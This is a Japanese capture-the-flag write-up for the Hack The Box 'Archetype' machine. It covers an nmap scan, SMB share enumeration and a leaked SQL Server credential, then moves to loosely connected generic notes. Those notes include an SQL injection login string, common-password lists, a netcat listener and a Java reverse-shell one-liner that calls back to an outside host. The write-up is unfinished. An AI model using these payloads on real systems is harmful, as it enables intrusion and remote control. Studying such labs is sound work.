# Machine - Archetype

イントロのマシン


## port scan

#ポート135 : #msrpc
#ポート139 : #NetBIOS 
#ポート445 : #SMB
#ポート1433:  #mf-sql-s Microsoft SQL Server


```text
└─$ nmap -sV -sC -Pn 10.129.45.139
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-18 22:15 EST
Nmap scan report for 10.129.45.139
Host is up (0.86s latency).
Not shown: 996 closed ports
PORT     STATE SERVICE      VERSION
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds Windows Server 2019 Standard 17763 microsoft-ds
1433/tcp open  ms-sql-s     Microsoft SQL Server 2017 14.00.1000.00; RTM
| ms-sql-ntlm-info: 
|   Target_Name: ARCHETYPE
|   NetBIOS_Domain_Name: ARCHETYPE
|   NetBIOS_Computer_Name: ARCHETYPE
|   DNS_Domain_Name: Archetype
|   DNS_Computer_Name: Archetype
|_  Product_Version: 10.0.17763
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2021-11-19T03:12:45
|_Not valid after:  2051-11-19T03:12:45
|_ssl-date: 2021-11-19T03:19:29+00:00; +2s from scanner time.
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 1h36m02s, deviation: 3h34m42s, median: 1s
| ms-sql-info: 
|   10.129.45.139:1433: 
|     Version: 
|       name: Microsoft SQL Server 2017 RTM
|       number: 14.00.1000.00
|       Product: Microsoft SQL Server 2017
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| smb-os-discovery: 
|   OS: Windows Server 2019 Standard 17763 (Windows Server 2019 Standard 6.3)
|   Computer name: Archetype
|   NetBIOS computer name: ARCHETYPE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2021-11-18T19:18:42-08:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   2.02: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2021-11-19T03:18:41
|_  start_date: N/A


```

## Access

SMBに繋いでみる。
フォルダ名が末尾$だと、管理者権限が必要。
backupsは管理者権限が不要とわかる。
```text
┌──(kali㉿kali)-[~]
└─$ smbclient -L 10.129.45.139                                       
Enter WORKGROUP\kali's password: 

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        backups         Disk      
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
tstream_smbXcli_np_destructor: cli_close failed on pipe srvsvc. Error was NT_STATUS_IO_TIMEOUT
SMB1 disabled -- no workgroup available
                                          
┌──(kali㉿kali)-[~]
└─$ smbclient //10.129.45.139/backups 
smb: \> dir
  .                                   D        0  Mon Jan 20 07:20:57 2020
  ..                                  D        0  Mon Jan 20 07:20:57 2020
  prod.dtsConfig                     AR      609  Mon Jan 20 07:23:02 2020

                5056511 blocks of size 4096. 2545486 blocks available
smb: \> get prod.dtsConfig 

```


```text
┌──(kali㉿kali)-[~]
└─$ cat prod.dtsConfig                                               
<DTSConfiguration>
    <DTSConfigurationHeading>
        <DTSConfigurationFileInfo GeneratedBy="..." GeneratedFromPackageName="..." GeneratedFromPackageID="..." GeneratedDate="20.1.2019 10:01:34"/>
    </DTSConfigurationHeading>
    <Configuration ConfiguredType="Property" Path="\Package.Connections[Destination].Properties[ConnectionString]" ValueType="String">
        <ConfiguredValue>Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;Provider=SQLNCLI10.1;Persist Security Info=True;Auto Translate=False;</ConfiguredValue>
    </Configuration>
</DTSConfiguration> 
```                                                                                                                                     

prod.dtsConfig を見てみると、ID/Passwordが記載されていた。
```UserID=ARCHETYPE\sql_svc, Password=M3g4c0rp123```

このファイルは、MicrosoftのSQL Serverの設定ファイルらしい。
#ポート1433 のサービスで使えそうだ。

## Connect to SQL Server

#impacket [github](https://github.com/SecureAuthCorp/impacket/tree/impacket_0_9_24/examples) というpythonライブラリに、mssqlclient.pyというモノがある。


```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
```














ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

ブラウザにログインして、それっぽいID/PWで試し見る
```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

ソフトバージョンをもとに、github等で脆弱性まとめがないか探してみる。
ついでに、mfsconsole関連で攻撃方法がないか調べてみる。